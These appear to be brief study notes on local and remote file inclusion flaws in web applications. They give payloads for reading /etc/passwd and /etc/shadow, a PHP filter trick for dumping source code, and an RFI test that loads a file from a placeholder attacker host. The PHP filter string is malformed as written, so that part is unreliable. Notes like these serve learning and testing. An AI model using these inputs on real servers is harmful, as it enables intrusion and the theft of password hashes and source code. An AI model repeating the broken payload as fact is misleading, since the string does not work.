# [File Inclusion](https://docs.google.com/document/d/1v6jbax1MHpbRt7WPY90BeZ21Q8d_uIp6YvVfel9WPkM/edit)
  > A local file inclusion vulnerability allows the attacker to specify a file local to the target server for either display or rendering.  For instance, a poorly constructed web application could allow the attacker to display the underlying source code of a page or an arbitrary file like /etc/passwd.  If the vulnerability allows the attacker to specify a remote source for inclusion, this allows things like a remote web shell to be included.

* By abusing LFI you can add `?page=/etc/passwd` to view the contents of /etc/passwd
  * If permission sets allow for it you can also view /etc/shadow

* To abuse LFI you you need to understand what code is running on the server. To view the code, encode it in base64 then use a URL decoder to read what the contents are. 
  * To encode the script append `?page=php:/filter/convert_base64-encode/resource=index.php`

* Remote File Inclusion works similar to LFI, but can run files from another machine onto the target
  * To test RFI append `?page=http://IP_ADDR/rfi.html`


